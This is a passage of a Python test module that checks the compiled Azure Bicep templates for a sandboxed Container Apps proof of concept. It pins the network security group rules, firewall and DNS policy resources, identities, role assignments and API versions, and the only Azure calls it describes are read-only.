"""Tests for the PoC's Azure runtime templates (WI#12, ``infra/``).

Scope: authoring and validation only. Nothing here deploys anything. The only
real Azure calls are ``az account show`` and ``az deployment sub what-if``, which
are read-only. ``infra/deploy.sh`` is run only against a stub ``az`` on PATH that
records its arguments; the real deployment is the operator's.

Hosts (does not itself satisfy) R-SANDBOX-* / R-EGRESS-GATEWAY on the ACA
substrate. Since WI#24 the sandbox jobs have their own environment, subnet and NSG
(WI#19 decision record, option S2): the sandbox NSG allows only its own subnet, the
gateway (the gateway environment's static IP /32 once the operator's second pass sets
it, the gateway subnet until then), the sandbox registry's private endpoint on 443
(an anonymous-pull Premium registry with public network access disabled), the two ACA
platform image tags (MicrosoftContainerRegistry, AzureFrontDoor.FirstParty) and a
documentary Azure DNS rule (NSGs do not filter 168.63.129.16 or 169.254.169.254 without
the AzurePlatform* tags, so it does not confine DNS to port 53); no AzureActiveDirectory, AzureMonitor, Internet or AzureCloud rule. The
gateway NSG keeps the tenant-wide ACA platform tags, and the image tags stay open to
task code, so the NSGs alone do NOT give the gateway-only property (docs/poc-design.md,
"Azure runtime", residual risks; the operator chose Azure Firewall, WI#16).

WI#16 adds the second egress layer and pins it here: Azure Firewall Basic with per-subnet
application rules and a final deny-all (its two public IPs are the only ones), a route table
per ACA subnet (0.0.0.0/0 to the firewall, /32 VnetLocal routes keeping the registry
endpoints direct), the VNet's DNS resolver policy (`.` Block from the first deploy, an exact
allowlist under the parent rule), a VNet flow log on the sandbox subnet (in the
subscription's existing Network Watcher, the one deployment outside the PoC resource group)
with its storage account, two more capped workspaces (the egress evidence and the sandbox
console logs; all three workspaces carry a daily-cap alert), and the probe
job (the only job definition, digest-pinned, no identity).

WI#27 adds the push host and pins it here: a VM in its own subnet (snet-build, its own NSG with
no inbound rule and its own route table to the firewall), no public IP, no password login,
Trusted Launch and encryption at host, an OS image pinned by version, and the push identity
(id-fap-push) attached to it alone; AcrPush on exactly the two registries for that identity
alone; the firewall's build-host collection (MCR and the package indexes, from snet-build
only); the private-endpoint NSG admitting snet-build to both registries' endpoints. And the
image-allowlist contract (R-IMAGE-ALLOWLIST, #28): every container image reference in the
deployed tree is a registry@sha256 digest listed in catalogue/images.json. WI#27 fix round 1
adds: the push host's first-boot cloud-init (customData, its exact bytes pinned: the container
engine with BuildKit's network-host entitlement off and DOCKER-USER drops for the metadata
service and the wireserver), snet-build without default outbound access, the build NSG narrowed
from Internet to the build sources' tags and range, pypi.org out of the build egress, ACA
container templates as literal JSON with image-shaped strings scanned under any key, and a
source scan of every infra/**/*.bicep for image literals (an unreferenced module included).
WI#27 fix round 2 adds: in ACA resources no expression-valued key, registry hosts matched
case-insensitively (also in the source scan), fail-closed on any string-building expression
(concat(), format(), ...), and variables() and passed parameters followed; the cloud-init installs
the buildx plugin, writes daemon.json only after the packages, updates the packages before Docker
starts, runs fail-fast in a pinned order, and refuses a missing DOCKER-USER chain.
WI#27 fix round 3 (operator decision 2026-10-21) replaces the ACA image scan with an allowlist by
construction: in every Microsoft.App resource, ASCII keys unique after case-folding, every ARM
expression at a pinned (type, path) (ACA_EXPRESSION_ALLOWLIST) and followed fail-closed, and every
`image` value a listed literal digest; the what-if image loop reads keys the same way and admits no
expression in a Microsoft.App payload. The SSH key credential exemption is pinned to its two
templates (main and the push host module).

Plain tests compile every template with Bicep (the standalone ``bicep`` CLI if it
is present, otherwise ``az bicep``) and check the compiled ARM JSON. Every security
property is asserted on the WHOLE compiled tree that main.bicep deploys (main plus
every nested module template, ``TREE_CHECKS``), never on a module file compiled or
read in isolation: main.bicep could point at a weakened copy of a module and leave
the original as a decoy. That is structural: ``_build`` compiles main.bicep trees
only, and the compile-only test uses ``_diagnostics``, which never returns a template.
``test_no_module_file_assertions_outside_the_tree`` is a guard against mistakes on top
of that, not a proof. Properties that live only in the sources (silenced warnings,
region literals, credential text) are ``SOURCE_CHECKS`` over main's source closure.
Each check is shown to bite by ``test_tree_contract_rejects_mutation`` (compiled
mutated scratch copies of ``infra/``, including decoy modules) or, where Bicep cannot
emit the shape, ``test_tree_contract_rejects_synthetic_mutation``. Warnings count as
failures. Tests marked ``azure`` need an active ``az login`` session. They run by
default and fail, rather than skip, when there is none.
"""

from __future__ import annotations

import ast
import base64
import copy
import functools
import hashlib
import ipaddress
import json
import os
import re
import shutil
import subprocess
import tempfile
from dataclasses import dataclass
from functools import cache
from pathlib import Path

import pytest

from poc.sandbox import images as image_allowlist

ROOT = Path(__file__).resolve().parent.parent
INFRA = ROOT / "infra"
CONSTANTS = INFRA / "constants.bicep"
MAIN = INFRA / "main.bicep"
DEPLOY_SH = INFRA / "deploy.sh"
TEMPLATES = sorted(INFRA.rglob("*.bicep"))

SUBSCRIPTION = os.environ.get("FAP_POC_SUBSCRIPTION", "development-platfrom-st")
# The operator's second deployment pass (WI#24): the gateway environment's static IP. When
# set, the azure-marked what-if passes it like infra/deploy.sh does.
GATEWAY_STATIC_IP = os.environ.get("FAP_POC_GATEWAY_STATIC_IP", "")

# Built-in roles: AcrPull for the two pull identities on the gateway registry, and (WI#27)
# AcrPush for the push identity on each of the two registries. The only roles the templates
# may assign.
ACR_PULL_ROLE_ID = "7f951dda-4ed3-4680-a7ca-43fe172d538d"
ACR_PUSH_ROLE_ID = "8311e382-0749-4cb8-b61a-304f252e45ec"
PULL_IDENTITY_NAMES = {"id-fap-sandbox-pull", "id-fap-gateway"}
# The push host's identity (WI#27): AcrPush on both registries, attached to the push host VM only.
PUSH_IDENTITY_NAME = "id-fap-push"
IDENTITY_NAMES = PULL_IDENTITY_NAMES | {PUSH_IDENTITY_NAME}

# Every resource declaration in the compiled tree (main + nested modules), by type:
# type -> number of declarations. A type that is not listed (public IP, NAT
# gateway, route table, peering, child subnet or security rule, role definition, container
# app, registry token or scope map, cache rule, credential set, ...) fails, and so does
# another declaration of a listed type (a fourth NSG, a second VNet, a third registry,
# private endpoint or DNS zone, ...). `existing` references are pinned separately.
EXPECTED_TREE_DECLARATIONS = {
    "Microsoft.Resources/resourceGroups": 1,
    "Microsoft.Resources/deployments": 15,
    # The gateway environment's workspace and (WI#16) two more capped ones, the bypass evidence
    # (firewall and DNS logs) and the sandbox environment's console/system logs, each with its
    # daily-cap alert (one logAnalytics.bicep per workspace).
    "Microsoft.OperationalInsights/workspaces": 3,
    "Microsoft.Insights/scheduledQueryRules": 3,
    # One per non-firewall subnet (WI#24): gateway, sandbox, private endpoints; and (WI#27) build.
    "Microsoft.Network/networkSecurityGroups": 4,
    "Microsoft.Network/virtualNetworks": 1,
    # WI#16: one route table per ACA subnet; WI#27: one for snet-build.
    "Microsoft.Network/routeTables": 3,
    # WI#16: Azure Firewall Basic, its policy and two rule collection groups (WI#27: three, with
    # the push host's), and its two public IPs (data plane and management), the only public IPs
    # in the tree.
    "Microsoft.Network/azureFirewalls": 1,
    "Microsoft.Network/firewallPolicies": 1,
    "Microsoft.Network/firewallPolicies/ruleCollectionGroups": 3,
    "Microsoft.Network/publicIPAddresses": 2,
    # WI#16: the VNet's DNS resolver policy with its three domain lists and rules and one VNet link.
    "Microsoft.Network/dnsResolverPolicies": 1,
    "Microsoft.Network/dnsResolverDomainLists": 3,
    "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules": 3,
    "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks": 1,
    # WI#16: the sandbox subnet's flow log (a child of the existing Network Watcher) and its storage.
    "Microsoft.Network/networkWatchers/flowLogs": 1,
    "Microsoft.Storage/storageAccounts": 1,
    # WI#16: the probe job, the only job definition.
    "Microsoft.App/jobs": 1,
    # The two pull identities and (WI#27) the push identity.
    "Microsoft.ManagedIdentity/userAssignedIdentities": 3,
    # The gateway registry (WI#17) and the anonymous-pull sandbox registry (WI#24).
    "Microsoft.ContainerRegistry/registries": 2,
    # One AcrPull copy loop over the two pull identities, and (WI#27) one AcrPush per registry.
    "Microsoft.Authorization/roleAssignments": 3,
    # WI#27: the push host VM and its one NIC (no public IP).
    "Microsoft.Compute/virtualMachines": 1,
    "Microsoft.Network/networkInterfaces": 1,
    # The gateway environment and the sandbox environment (WI#24), each with its diagnostic
    # setting; WI#16 adds the firewall's and the DNS policy's.
    "Microsoft.App/managedEnvironments": 2,
    "Microsoft.Insights/diagnosticSettings": 4,
    # Each registry's private link, declared with the registries in acr.bicep.
    "Microsoft.Network/privateEndpoints": 2,
    "Microsoft.Network/privateEndpoints/privateDnsZoneGroups": 2,
    # privatelink.azurecr.io (acr.bicep) and the gateway environment's default domain (gatewayDns.bicep),
    # each with one VNet link; the latter has one wildcard A record.
    "Microsoft.Network/privateDnsZones": 2,
    "Microsoft.Network/privateDnsZones/virtualNetworkLinks": 2,
    "Microsoft.Network/privateDnsZones/A": 1,
}
# `existing` references: the AcrPull identity lookup, the subscription's Network Watcher (the flow
# log's parent) and the DNS policy the gateway DNS module adds its rule to (WI#16); the push
# identity's lookups for its AcrPush assignments and for the push host VM (WI#27).
EXPECTED_TREE_EXISTING = {"Microsoft.ManagedIdentity/userAssignedIdentities": 3, "Microsoft.Network/networkWatchers": 1,
                          "Microsoft.Network/dnsResolverPolicies": 1}
# apiVersion of every declaration (and `existing` reference) in the tree. A different version
# is a different resource schema (new properties, changed defaults), so it is reviewed, not
# inherited. `deployments` is the version Bicep emits for modules (a Bicep upgrade may move it).
# Registries moved to 2025-04-01 in WI#24: the first GA version with `anonymousPullEnabled`,
# so both registries set it explicitly. Verified: Bicep 0.38.5's RegistryProperties type for
# 2025-04-01 lists exactly 2023-07-01's properties plus `anonymousPullEnabled`. Not compared:
# other parts of the schema, child types and service-side defaults.
EXPECTED_API_VERSIONS = {
    "Microsoft.Resources/resourceGroups": "2024-03-01",
    "Microsoft.Resources/deployments": "2025-04-01",
    "Microsoft.OperationalInsights/workspaces": "2023-09-01",
    "Microsoft.Network/networkSecurityGroups": "2024-05-01",
    "Microsoft.Network/virtualNetworks": "2024-05-01",
    "Microsoft.ManagedIdentity/userAssignedIdentities": "2023-01-31",
    "Microsoft.ContainerRegistry/registries": "2025-04-01",
    "Microsoft.Authorization/roleAssignments": "2022-04-01",
    "Microsoft.App/managedEnvironments": "2024-03-01",
    "Microsoft.Insights/diagnosticSettings": "2021-05-01-preview",
    "Microsoft.Network/privateEndpoints": "2024-05-01",
    "Microsoft.Network/privateEndpoints/privateDnsZoneGroups": "2024-05-01",
    "Microsoft.Network/privateDnsZones": "2024-06-01",
    "Microsoft.Network/privateDnsZones/virtualNetworkLinks": "2024-06-01",
    "Microsoft.Network/privateDnsZones/A": "2024-06-01",
    # WI#16. DNS resolver policy: 2025-05-01 is its first GA version (2023-07-01-preview before).
    "Microsoft.Insights/scheduledQueryRules": "2023-12-01",
    "Microsoft.Network/routeTables": "2024-05-01",
    "Microsoft.Network/azureFirewalls": "2024-05-01",
    "Microsoft.Network/firewallPolicies": "2024-05-01",
    "Microsoft.Network/firewallPolicies/ruleCollectionGroups": "2024-05-01",
    "Microsoft.Network/publicIPAddresses": "2024-05-01",
    "Microsoft.Network/dnsResolverPolicies": "2025-05-01",
    "Microsoft.Network/dnsResolverDomainLists": "2025-05-01",
    "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules": "2025-05-01",
    "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks": "2025-05-01",
    "Microsoft.Network/networkWatchers": "2024-05-01",
    "Microsoft.Network/networkWatchers/flowLogs": "2024-05-01",
    "Microsoft.Storage/storageAccounts": "2024-01-01",
    "Microsoft.App/jobs": "2024-03-01",
    # WI#27. Virtual machines: 2024-07-01 carries securityProfile (Trusted Launch, encryption at
    # host) and storageProfile.diskControllerType; a live what-if accepted it (2026-10-17).
    "Microsoft.Compute/virtualMachines": "2024-07-01",
    "Microsoft.Network/networkInterfaces": "2024-05-01",
}
# Top-level keys a resource may carry. Anything else (condition, identity, kind, zones,
# extendedLocation, plan, managedBy, subscriptionId, ...) fails: a `condition` could switch
# off the NSG or the diagnostic setting without removing it from the template.
RESOURCE_KEYS = {"type", "apiVersion", "name", "location", "tags", "sku", "properties", "dependsOn",
                 "copy", "existing", "scope", "resourceGroup"}
# The type-scoped exceptions: a storage account must carry `kind` (pinned to StorageV2 by
# _check_flow_logs), and (WI#27) the push host VM carries `identity` (exactly the push identity,
# pinned by _check_identities and _check_push_host). No other resource may.
TYPE_RESOURCE_KEYS = {"Microsoft.Storage/storageAccounts": {"kind"}, "Microsoft.Compute/virtualMachines": {"identity"}}
# Main's deploy-time parameters and their defaults. The NSG rules are written against the
# subnet prefixes, the endpoint IPs derived from privateEndpointSubnetPrefix and the gateway
# destination derived from gatewayStaticIp, so their values are part of the contract (the
# live what-if resolves them). gatewayStaticIp is empty until the operator's second pass.
# WI#27: snet-build's prefix, and the push host's SSH public key, which has NO default (None):
# the operator passes it at deploy time, so no key material is in the tree.
EXPECTED_MAIN_PARAMS = {"vnetAddressPrefix": "10.40.0.0/16", "infraSubnetPrefix": "10.40.0.0/24",
                        "privateEndpointSubnetPrefix": "10.40.1.0/27", "sandboxSubnetPrefix": "10.40.2.0/26",
                        "firewallSubnetPrefix": "10.40.3.0/26", "firewallManagementSubnetPrefix": "10.40.3.64/26",
                        "buildSubnetPrefix": "10.40.4.0/28", "pushHostSshPublicKey": None, "gatewayStaticIp": ""}
# The prefix parameters main passes to the network module unchanged.
NETWORK_PREFIX_PARAMS = ("vnetAddressPrefix", "infraSubnetPrefix", "privateEndpointSubnetPrefix", "sandboxSubnetPrefix",
                         "firewallSubnetPrefix", "firewallManagementSubnetPrefix", "buildSubnetPrefix")
# A syntactically valid OpenSSH ed25519 public key whose 32 key bytes are all zero (a low-order
# curve point, which no Ed25519 key generation yields): no private key exists for it, so it is no
# key material. The offline deploy.sh tests and the read-only
# what-if pass it for pushHostSshPublicKey (nothing is deployed with it).
PLACEHOLDER_SSH_PUBLIC_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
# Main's outputs: what a deployment hands back to the operator (ids, names, client ids, the
# gateway environment's static IP for the second pass; no secret). A new output is a new
# disclosure surface, so the set is pinned.
EXPECTED_MAIN_OUTPUTS = {
    "resourceGroupName", "location", "containerAppsEnvironmentId", "containerAppsEnvironmentDefaultDomain",
    "containerAppsEnvironmentStaticIp", "sandboxContainerAppsEnvironmentId", "infraSubnetId", "sandboxSubnetId",
    "nsgId", "sandboxNsgId", "privateEndpointNsgId", "acrName", "acrLoginServer", "sandboxAcrName",
    "sandboxAcrLoginServer", "logAnalyticsWorkspaceId", "sandboxPullIdentityId", "sandboxPullClientId",
    "gatewayIdentityId", "gatewayClientId",
    # WI#16: the separate workspace, the firewall's actual private IP (the routes' next hop, read
    # back through the firewall module's guard) and the probe job's name.
    "egressLogAnalyticsWorkspaceId", "firewallPrivateIp", "probeJobName",
    # WI#27: the push host VM's name (the run-command target).
    "pushHostName",
}
# The Bicep CLI these pins were taken with. EXPECTED_API_VERSIONS["Microsoft.Resources/deployments"]
# (the version Bicep emits for modules) and MUTATION_WARNINGS (linter codes) depend on it.
BICEP_VERSION = "0.38.5"
# Only these declarations may be copy loops (a loop would multiply anything else).
EXPECTED_COPY_LOOPS = {
    ("Microsoft.Authorization/roleAssignments", False),
    ("Microsoft.ManagedIdentity/userAssignedIdentities", True),  # the `existing` lookup
}

# Resolved what-if inventory (deployments are not resources): type -> count, for an
# already-deployed resource group. Before the first deploy, what-if cannot name the gateway
# DNS zone (its name is the gateway environment's default domain, known only once that
# environment exists), so it reports those resources Unsupported (GATEWAY_DNS_TYPES; see
# _check_what_if) and the first-deploy inventory lacks them.
EXPECTED_WHAT_IF_RESOURCES = {
    "Microsoft.Resources/resourceGroups": 1,
    "Microsoft.OperationalInsights/workspaces": 3,
    "Microsoft.Insights/scheduledQueryRules": 3,
    "Microsoft.Network/routeTables": 3,
    "Microsoft.Network/azureFirewalls": 1,
    "Microsoft.Network/firewallPolicies": 1,
    "Microsoft.Network/firewallPolicies/ruleCollectionGroups": 3,
    "Microsoft.Network/publicIPAddresses": 2,
    "Microsoft.Network/dnsResolverPolicies": 1,
    "Microsoft.Network/dnsResolverDomainLists": 3,
    "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules": 3,
    "Microsoft.Network/dnsResolverPolicies/virtualNetworkLinks": 1,
    "Microsoft.Network/networkWatchers/flowLogs": 1,
    "Microsoft.Storage/storageAccounts": 1,
    "Microsoft.App/jobs": 1,
    "Microsoft.Network/networkSecurityGroups": 4,
    "Microsoft.Network/virtualNetworks": 1,
    "Microsoft.ManagedIdentity/userAssignedIdentities": 3,
    "Microsoft.ContainerRegistry/registries": 2,
    # Two AcrPull (the copy loop) and two AcrPush (WI#27).
    "Microsoft.Authorization/roleAssignments": 4,
    "Microsoft.Compute/virtualMachines": 1,
    "Microsoft.Network/networkInterfaces": 1,
    "Microsoft.App/managedEnvironments": 2,
    "Microsoft.Insights/diagnosticSettings": 4,
    "Microsoft.Network/privateEndpoints": 2,
    "Microsoft.Network/privateEndpoints/privateDnsZoneGroups": 2,
    "Microsoft.Network/privateDnsZones": 2,
    "Microsoft.Network/privateDnsZones/virtualNetworkLinks": 2,
    "Microsoft.Network/privateDnsZones/A": 1,
}
# The gateway DNS module's resources by their symbol in gatewayDns.bicep (what-if names them
# in an Unsupported reason before the first deploy).
GATEWAY_DNS_TYPES = {"zone": "Microsoft.Network/privateDnsZones", "wildcard": "Microsoft.Network/privateDnsZones/A",
                     "vnetLink": "Microsoft.Network/privateDnsZones/virtualNetworkLinks"}
# Everything the gateway DNS module declares: the zone, its record and link, and (WI#16) the DNS
# resolver policy's gateway entry (a domain list and the `allow-gateway` rule on the existing policy).
GATEWAY_DNS_MODULE_TYPES = sorted([*GATEWAY_DNS_TYPES.values(), "Microsoft.Network/dnsResolverDomainLists",
                                   "Microsoft.Network/dnsResolverPolicies/dnsSecurityRules"])

# The NSGs, one per subnet, by the names main passes.
GATEWAY_NSG = "nsg-fap-aca-infra"
SANDBOX_NSG = "nsg-fap-aca-sandbox"
PE_NSG = "nsg-fap-private-endpoints"
BUILD_NSG = "nsg-fap-build"
# The complete rule set of each NSG, per direction:
#   name -> (access, priority, protocol, source, source port, destination, destination port).
# Placeholders: "<infra>" the gateway subnet prefix, "<sandbox>" the sandbox subnet prefix,
# "<gateway>" the gateway destination (main's gatewayDestinationPrefix: the gateway
# environment's static IP /32 once set, the gateway subnet until then), "<registry-ip>" /
# "<data-ip>" the gateway registry endpoint's two static IPs and "<sandbox-registry-ip>" /
# "<sandbox-data-ip>" the sandbox registry endpoint's (EXPECTED_ENDPOINT_IP_VARS), "<build>" the
# push host subnet prefix (WI#27). Any rule
# that is added, removed, widened, narrowed, reordered or renamed fails the tests. Image
# pulls reach each registry only through its private endpoint, on 443, to exactly its two
# addresses, each from its own ACA subnet only, never the whole private-endpoint subnet: a
# private endpoint created there outside the template stays unreachable. There is no
# AzureContainerRegistry or Storage service tag rule, since either opens every tenant's
# registries or storage accounts in the region. The gateway NSG keeps the tenant-wide
# AzureActiveDirectory and AzureMonitor tags (a residual; see docs/poc-design.md); the
# sandbox NSG has neither (SANDBOX_FORBIDDEN_DESTINATIONS).
EXPECTED_NSG_RULES = {
    GATEWAY_NSG: {
        "Outbound": {
            # ACA environment-internal traffic.
            "AllowIntraSubnetOutbound": ("Allow", 100, "*", "<infra>", "*", "<infra>", "*"),
            # Image pulls: gateway subnet -> the gateway registry endpoint's two IPs, 443 only (WI#17).
            "AllowAcrRegistryEndpointOutbound": ("Allow", 150, "Tcp", "<infra>", "*", "<registry-ip>", "443"),
            "AllowAcrDataEndpointOutbound": ("Allow", 151, "Tcp", "<infra>", "*", "<data-ip>", "443"),
            # ACA platform dependencies (tenant-wide tags; not gateway-only).
            "AllowAzureDnsOutbound": ("Allow", 200, "*", "<infra>", "*", "168.63.129.16", "53"),
            "AllowPlatformMcrOutbound": ("Allow", 210, "Tcp", "<infra>", "*", "MicrosoftContainerRegistry", "443"),
            "AllowPlatformMcrFrontDoorOutbound": ("Allow", 211, "Tcp", "<infra>", "*", "AzureFrontDoor.FirstParty", "443"),
            "AllowPlatformEntraIdOutbound": ("Allow", 220, "Tcp", "<infra>", "*", "AzureActiveDirectory", "443"),
            "AllowPlatformAzureMonitorOutbound": ("Allow", 230, "Tcp", "<infra>", "*", "AzureMonitor", "443"),
            "DenyAllOutbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
        "Inbound": {
            "AllowIntraSubnetInbound": ("Allow", 100, "*", "<infra>", "*", "<infra>", "*"),
            "AllowAzureLoadBalancerInbound": ("Allow", 110, "*", "AzureLoadBalancer", "*", "<infra>", "*"),
            # The gateway path from the sandbox environment (WI#24): TCP 443 to the gateway destination only.
            "AllowSandboxToGatewayInbound": ("Allow", 140, "Tcp", "<sandbox>", "*", "<gateway>", "443"),
            "DenyAllInbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
    },
    SANDBOX_NSG: {
        "Outbound": {
            # ACA requires intra-subnet traffic.
            "AllowSandboxIntraSubnetOutbound": ("Allow", 100, "*", "<sandbox>", "*", "<sandbox>", "*"),
            # The gateway path: TCP 443 to the gateway destination only.
            "AllowGatewayOutbound": ("Allow", 110, "Tcp", "<sandbox>", "*", "<gateway>", "443"),
            # Anonymous image pulls: the sandbox registry endpoint's two IPs, 443 only.
            "AllowSandboxAcrRegistryEndpointOutbound": ("Allow", 150, "Tcp", "<sandbox>", "*", "<sandbox-registry-ip>", "443"),
            "AllowSandboxAcrDataEndpointOutbound": ("Allow", 151, "Tcp", "<sandbox>", "*", "<sandbox-data-ip>", "443"),
            # ACA platform: the two load-bearing image tags, and DNS (documentary: NSGs do not
            # filter 168.63.129.16 without the AzurePlatformDNS tag, so this does not limit it to 53).
            "AllowSandboxAzureDnsOutbound": ("Allow", 200, "*", "<sandbox>", "*", "168.63.129.16", "53"),
            "AllowSandboxPlatformMcrOutbound": ("Allow", 210, "Tcp", "<sandbox>", "*", "MicrosoftContainerRegistry", "443"),
            "AllowSandboxPlatformMcrFrontDoorOutbound": ("Allow", 211, "Tcp", "<sandbox>", "*",
                                                         "AzureFrontDoor.FirstParty", "443"),
            "DenyAllOutbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
        "Inbound": {
            "AllowSandboxIntraSubnetInbound": ("Allow", 100, "*", "<sandbox>", "*", "<sandbox>", "*"),
            "AllowSandboxAzureLoadBalancerInbound": ("Allow", 110, "*", "AzureLoadBalancer", "*", "<sandbox>", "*"),
            "DenyAllInbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
    },
    PE_NSG: {
        "Outbound": {
            # Private endpoints initiate nothing (replies to allowed inbound flows are stateful).
            "DenyAllOutbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
        "Inbound": {
            # Each ACA subnet reaches its own registry's endpoint only (the subnet's NSG policies are Enabled).
            "AllowAcrRegistryEndpointInbound": ("Allow", 120, "Tcp", "<infra>", "*", "<registry-ip>", "443"),
            "AllowAcrDataEndpointInbound": ("Allow", 121, "Tcp", "<infra>", "*", "<data-ip>", "443"),
            "AllowSandboxAcrRegistryEndpointInbound": ("Allow", 130, "Tcp", "<sandbox>", "*", "<sandbox-registry-ip>", "443"),
            "AllowSandboxAcrDataEndpointInbound": ("Allow", 131, "Tcp", "<sandbox>", "*", "<sandbox-data-ip>", "443"),
            # WI#27: the push host reaches both registries' endpoints (it pushes to both).
            "AllowBuildAcrRegistryEndpointInbound": ("Allow", 140, "Tcp", "<build>", "*", "<registry-ip>", "443"),
            "AllowBuildAcrDataEndpointInbound": ("Allow", 141, "Tcp", "<build>", "*", "<data-ip>", "443"),
            "AllowBuildSandboxAcrRegistryEndpointInbound": ("Allow", 142, "Tcp", "<build>", "*", "<sandbox-registry-ip>",
                                                            "443"),
            "AllowBuildSandboxAcrDataEndpointInbound": ("Allow", 143, "Tcp", "<build>", "*", "<sandbox-data-ip>", "443"),
            "DenyAllInbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
    },
    # WI#27: the push host. No inbound rule at all (run-command reaches the VM through its agent).
    # Out: both registries' endpoints (443), documentary DNS, and HTTPS to the build sources'
    # address ranges only (fix round 1, S-M3; no Internet rule): MCR's two tags (as on the ACA
    # subnets), packages.microsoft.com's AzureFrontDoor.Frontend and files.pythonhosted.org's
    # Fastly range (no tag exists; the range it resolved to and Fastly publishes, 2026-10-18).
    # The route table hands these flows to the firewall, whose build-host collection admits only
    # BUILD_FQDNS by SNI.
    BUILD_NSG: {
        "Outbound": {
            "AllowBuildAcrRegistryEndpointOutbound": ("Allow", 150, "Tcp", "<build>", "*", "<registry-ip>", "443"),
            "AllowBuildAcrDataEndpointOutbound": ("Allow", 151, "Tcp", "<build>", "*", "<data-ip>", "443"),
            "AllowBuildSandboxAcrRegistryEndpointOutbound": ("Allow", 152, "Tcp", "<build>", "*", "<sandbox-registry-ip>",
                                                             "443"),
            "AllowBuildSandboxAcrDataEndpointOutbound": ("Allow", 153, "Tcp", "<build>", "*", "<sandbox-data-ip>", "443"),
            "AllowBuildAzureDnsOutbound": ("Allow", 200, "*", "<build>", "*", "168.63.129.16", "53"),
            "AllowBuildMcrOutbound": ("Allow", 300, "Tcp", "<build>", "*", "MicrosoftContainerRegistry", "443"),
            "AllowBuildMcrFrontDoorOutbound": ("Allow", 301, "Tcp", "<build>", "*", "AzureFrontDoor.FirstParty", "443"),
            "AllowBuildPackagesOutbound": ("Allow", 302, "Tcp", "<build>", "*", "AzureFrontDoor.Frontend", "443"),
            "AllowBuildPythonFilesOutbound": ("Allow", 303, "Tcp", "<build>", "*", "151.101.0.0/16", "443"),
            "DenyAllOutbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
        "Inbound": {
            "DenyAllInbound": ("Deny", 4096, "*", "*", "*", "*", "*"),
        },
    },
}
# Destinations no Allow rule of the sandbox NSG may name, also under a regional suffix
# (`AzureCloud.SwedenCentral`). Checked on its own, ahead of the exact rule set, so it holds
# even if that set is re-pinned: task code must get no Entra or Azure Monitor egress (WI#19 S2)
# and no tenant-wide or Internet route.
SANDBOX_FORBIDDEN_DESTINATIONS = ("Internet", "AzureCloud", "AzureActiveDirectory", "AzureMonitor",
                                  "AzureContainerRegistry", "Storage", "*", "0.0.0.0/0")
RULE_FIELDS = ("access", "priority", "protocol", "sourceAddressPrefix", "sourcePortRange",
               "destinationAddressPrefix", "destinationPortRange")
# Anything else on a rule (plural prefixes/ranges, application security groups, ...)
# could quietly widen it, so it must be absent or empty. Read-only state is tolerated.
RULE_TOLERATED_KEYS = {"description", "direction", "provisioningState", *RULE_FIELDS}
# Where sandbox jobs may reach the gateway: main's one derivation from gatewayStaticIp, passed
# unchanged to the network module (sandbox NSG outbound and gateway NSG inbound). A static IP
# that is not canonical (it must equal its own /32 network) or lies outside the gateway subnet
# makes the deployment fail (ARM `fail()`; test_gateway_static_ip_guard_evaluates_offline and a
# read-only what-if show it) instead of becoming a sandbox allow rule.
EXPECTED_GATEWAY_DESTINATION_VAR = (
    "[if(empty(parameters('gatewayStaticIp')), parameters('infraSubnetPrefix'), "
    "if(not(equals(parseCidr(format('{0}/32', parameters('gatewayStaticIp'))).network, parameters('gatewayStaticIp'))), "
    "fail(format('gatewayStaticIp {0} is not a canonical IPv4 address', parameters('gatewayStaticIp'))), "
    "if(equals(parseCidr(format('{0}/{1}', parameters('gatewayStaticIp'), parseCidr(parameters('infraSubnetPrefix')).cidr))"
    ".network, parseCidr(parameters('infraSubnetPrefix')).network), format('{0}/32', parameters('gatewayStaticIp')), "
    "fail(format('gatewayStaticIp {0} is outside the gateway subnet {1}', parameters('gatewayStaticIp'), "
    "parameters('infraSubnetPrefix'))))))]")

# The VNet's subnets, by the names main passes, in declaration order. Subnets are selected
# BY NAME wherever they are used (never by position). WI#16 adds Azure Firewall's two subnets
# (names fixed by Azure), which carry no NSG and no route table; WI#27 the push host's.
ACA_SUBNET_NAME = "snet-aca-infra"
PE_SUBNET_NAME = "snet-private-endpoints"
SANDBOX_SUBNET_NAME = "snet-aca-sandbox"
FW_SUBNET_NAME = "AzureFirewallSubnet"
FW_MGMT_SUBNET_NAME = "AzureFirewallManagementSubnet"
BUILD_SUBNET_NAME = "snet-build"
EXPECTED_SUBNET_NAMES = [ACA_SUBNET_NAME, PE_SUBNET_NAME, SANDBOX_SUBNET_NAME, FW_SUBNET_NAME, FW_MGMT_SUBNET_NAME,
                         BUILD_SUBNET_NAME]
# Each subnet's prefix parameter and, except the firewall's, its own NSG (never shared, never swapped).
SUBNET_PREFIX_PARAMS = {ACA_SUBNET_NAME: "infraSubnetPrefix", PE_SUBNET_NAME: "privateEndpointSubnetPrefix",
                        SANDBOX_SUBNET_NAME: "sandboxSubnetPrefix", FW_SUBNET_NAME: "firewallSubnetPrefix",
                        FW_MGMT_SUBNET_NAME: "firewallManagementSubnetPrefix", BUILD_SUBNET_NAME: "buildSubnetPrefix"}
SUBNET_NSGS = {ACA_SUBNET_NAME: GATEWAY_NSG, PE_SUBNET_NAME: PE_NSG, SANDBOX_SUBNET_NAME: SANDBOX_NSG,
               BUILD_SUBNET_NAME: BUILD_NSG}
FIREWALL_SUBNETS = (FW_SUBNET_NAME, FW_MGMT_SUBNET_NAME)
SUBNET_KEYS = {"addressPrefix", "networkSecurityGroup", "delegations", "routeTable"}
VNET_KEYS = {"addressSpace", "subnets"}

# WI#16 route tables, one per ACA subnet (by the names main passes), each bound to its own subnet:
#   route name -> (address prefix, next hop type, next hop IP or None).
# The default route goes to the firewall; the /32 VnetLocal routes keep each subnet's own registry
# endpoint direct (with private-endpoint network policies Enabled, a wider route covering an
# endpoint could otherwise hairpin pulls through the firewall). No other route may cover an
